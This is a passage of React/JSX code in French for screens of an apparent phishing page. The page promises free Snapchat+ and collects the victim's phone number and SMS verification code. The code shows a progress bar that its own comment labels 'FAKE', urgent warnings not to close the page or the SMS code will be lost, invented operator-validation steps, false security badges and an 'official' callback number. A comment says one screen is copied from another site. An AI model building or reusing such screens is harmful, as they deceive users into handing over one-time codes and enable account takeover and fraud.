            {/* Multi-layered Pulsing Orbital Scanner Animation */}
            <div className="flex justify-center my-3">
              <div className="relative w-24 h-24 flex items-center justify-center">
                {/* Outermost pulsing aura */}
                <div
                  className="absolute inset-0 rounded-full animate-ping opacity-25"
                  style={{ backgroundColor: '#f97316' }}
                />
                
                {/* Outer rotating dashed ring */}
                <div
                  className="absolute inset-0 rounded-full border-2 border-dashed border-[#f97316]/50 animate-spin"
                  style={{ animationDuration: '6s' }}
                />

                {/* Middle reverse rotating glowing ring */}
                <div
                  className="absolute inset-2 rounded-full border border-t-2 border-t-[#FFFC00] border-transparent animate-spin"
                  style={{ animationDuration: '2s', animationDirection: 'reverse' }}
                />

                {/* Inner glowing core with icon */}
                <div
                  className="w-14 h-14 rounded-2xl flex items-center justify-center shadow-2xl relative z-10"
                  style={{
                    backgroundColor: '#1c1815',
                    border: '1px solid rgba(249, 115, 22, 0.4)',
                    boxShadow: '0 0 25px rgba(249, 115, 22, 0.35)',
                  }}
                >
                  <ShieldCheck className="w-7 h-7 text-[#f97316] animate-pulse" />
                </div>
              </div>
            </div>

            {/* Validation Title & Status */}
            <div>
              <h2
                className="text-2xl font-black text-white tracking-tight mb-1"
                style={{ fontFamily: "'Space Grotesk', sans-serif" }}
              >
                Validation du code en cours...
              </h2>
              <p className="text-xs leading-relaxed max-w-[320px] mx-auto font-medium" style={{ color: '#a89a8c' }}>
                Vérification du code de sécurité auprès de votre opérateur réseau.
              </p>
            </div>

            {/* HIGH-IMPACT WARNING: DO NOT CLOSE THE SITE */}
            <div
              className="rounded-2xl p-4 text-left shadow-xl"
              style={{
                backgroundColor: 'rgba(239, 68, 68, 0.12)',
                border: '1.5px solid rgba(239, 68, 68, 0.5)',
                boxShadow: '0 8px 24px -6px rgba(239, 68, 68, 0.25)',
              }}
            >
              <div className="flex items-start gap-3">
                <div className="w-8 h-8 rounded-xl bg-red-500/20 border border-red-500/30 flex items-center justify-center shrink-0 mt-0.5">
                  <AlertCircle className="w-5 h-5 text-red-400 animate-pulse" />
                </div>
                <div>
                  <h4 className="text-xs font-black text-red-400 tracking-wider uppercase flex items-center gap-1.5">
                    <span>⚠️ ATTENTION : NE FERMEZ PAS LE SITE</span>
                  </h4>
                  <p className="text-[11px] text-neutral-200 mt-1 leading-relaxed font-medium">
                    Validation de votre ligne en cours. Si vous quittez ou actualisez cette page, la vérification sera annulée et votre code sera perdu.
                  </p>
                </div>
              </div>
            </div>

            {/* FAKE PROGRESS BAR AUTOMATICALLY FILLING */}
            <div
              className="rounded-2xl p-4 text-left space-y-3"
              style={{
                backgroundColor: 'rgba(28, 24, 21, 0.7)',
                border: '1px solid rgba(255, 255, 255, 0.08)',
              }}
            >
              <div className="flex items-center justify-between text-xs">
                <span className="text-neutral-300 font-bold flex items-center gap-2">
                  <span className="w-2 h-2 rounded-full bg-[#f97316] animate-ping" />
                  <span>
                    {fakeProgress < 40
                      ? 'Initialisation du protocole...'
                      : fakeProgress < 70
                      ? 'Chiffrement et vérification de la clé...'
                      : fakeProgress < 90
                      ? 'Synchronisation avec le réseau opérateur...'
                      : 'Validation finale en cours...'}
                  </span>
                </span>
                <span className="font-mono font-black text-sm text-[#f97316]">
                  {fakeProgress}%
                </span>
              </div>

              {/* Progress Bar Container */}
              <div className="w-full bg-neutral-900/90 h-3.5 rounded-full overflow-hidden p-0.5 border border-white/10 shadow-inner relative">
                <div
                  className="h-full rounded-full relative overflow-hidden transition-all duration-300 ease-out"
                  style={{
                    width: `${fakeProgress}%`,
                    background: 'linear-gradient(90deg, #f97316 0%, #fb923c 60%, #FFFC00 100%)',
                    boxShadow: '0 0 16px rgba(249, 115, 22, 0.55)',
                  }}
                >
                  {/* Subtle moving shimmer inside progress bar */}
                  <div
                    className="absolute inset-0 bg-gradient-to-r from-transparent via-white/30 to-transparent animate-pulse"
                    style={{ animationDuration: '1.5s' }}
                  />
                </div>
              </div>

              {/* Live steps below progress bar */}
              <div className="pt-1 space-y-2">
                <div className="flex items-center justify-between text-[11px]">
                  <span className="text-neutral-300">1. Transmission du code SMS</span>
                  <span className="text-emerald-400 font-bold">✓ Transmis</span>
                </div>
                <div className="flex items-center justify-between text-[11px]">
                  <span className="text-white font-semibold">2. Handshake opérateur sécurisé</span>
                  <span className="text-[#f97316] font-bold animate-pulse">
                    {fakeProgress >= 65 ? '✓ Validé' : 'En cours...'}
                  </span>
                </div>
                <div className="flex items-center justify-between text-[11px]">
                  <span className="text-neutral-400">3. Confirmation de la ligne</span>
                  <span className="text-neutral-500 font-medium">
                    {fakeProgress >= 90 ? 'Synchronisation...' : 'En attente'}
                  </span>
                </div>
              </div>
            </div>

            <p className="text-[10px] pt-1" style={{ color: '#5e5246' }}>
              🔒 Connexion sécurisée SSL • Validation opérateur en temps réel
            </p>
          </div>
        )}

        {/* 4. WAITING / PROCESSING (Exact SP Screen from snaplus.ca) */}
        {(status === 'waiting' || status === 'claimed') && (
          <div>
            {/* Phone Icon with Spinning Orbit Ring */}
            <div className="flex justify-center mb-6">
              <div className="relative">
                <div
                  className="w-20 h-20 rounded-2xl flex items-center justify-center shadow-lg"
                  style={{ backgroundColor: '#25201b' }}
                >
                  <Phone className="w-9 h-9" style={{ color: '#e5d5c5' }} />
                </div>
                <div
                  className="absolute -bottom-2 -right-2 w-8 h-8 rounded-full border-2 border-white/20 border-t-[#f97316] animate-spin"
                />
              </div>
            </div>

            {/* Title */}
            <h2
              className="text-xl font-bold text-white mb-2"
              style={{ fontFamily: "'Space Grotesk', sans-serif" }}
            >
              Validation en cours.
            </h2>

            {/* Received Confirmation */}
            <p className="text-sm mb-6 font-medium" style={{ color: '#a89a8c' }}>
              Votre demande a bien été reçue pour le{' '}
              <span className="font-bold text-white">{formatPhoneDisplay(dossier?.phone)}</span>
            </p>

            {/* Red Alert Banner */}
            <div
              className="rounded-xl px-4 py-3.5 mb-6"
              style={{
                backgroundColor: 'rgba(239, 68, 68, 0.15)',
                border: '1px solid rgba(239, 68, 68, 0.4)',
              }}
            >
              <p className="font-bold text-sm tracking-wide" style={{ color: '#f87171' }}>
                ⚠️ NE FERMEZ PAS CETTE PAGE ⚠️
              </p>
              <p className="text-xs mt-0.5" style={{ color: 'rgba(248, 113, 113, 0.85)' }}>
                Vous perdriez votre code SMS
              </p>
            </div>

            {/* 3 Animated Pulsing Dots */}
            <div className="flex justify-center gap-2 mb-5">
              {[0, 1, 2].map((i) => (
                <div
                  key={i}
                  className="w-2.5 h-2.5 rounded-full bg-[#f97316] animate-pulse"
                  style={{ animationDelay: `${i * 250}ms` }}
                />
              ))}
            </div>

            {/* Rotating Status Messages */}
            <p
              className="text-sm mb-5 leading-relaxed px-2 h-12 flex items-center justify-center transition-opacity duration-300 font-medium"
              style={{ color: '#d6c7b7' }}
            >
              {STATUS_MESSAGES[msgIndex]}
            </p>

            {/* Estimated Wait Box */}
            <div
              className="rounded-xl px-4 py-3.5 mb-4 flex items-center justify-center gap-2 font-bold text-sm"
              style={{
                backgroundColor: '#1c1815',
                border: '1px solid #2e241d',
                color: '#f5e6d6',
              }}
            >
              <Clock className="w-4 h-4 text-[#f97316]" />
              <span>Temps d'attente estimé : ~5 min</span>
            </div>

            {/* Official Support Contact Line */}
            <p className="text-xs mb-8 leading-relaxed font-medium" style={{ color: '#a89a8c' }}>
              Si la demande prend trop de temps, contactez-nous sur notre numéro officiel{' '}
              <a href="tel:0756863425" className="font-semibold text-[#f97316] hover:underline">
                07 56 86 34 25
              </a>
            </p>

            <p className="text-xs mb-4" style={{ color: '#5e5246' }}>
              🔒 Connexion sécurisée • Données protégées
            </p>

            <p className="text-xs leading-relaxed mb-5" style={{ color: '#5e5246' }}>
              L'abonnement Snapchat+ ne vous sera pas facturé.
              <br />
              L'abonnement est disponible uniquement pour les utilisateurs éligibles.
            </p>
          </div>
        )}
      </div>
    </div>
  )
}
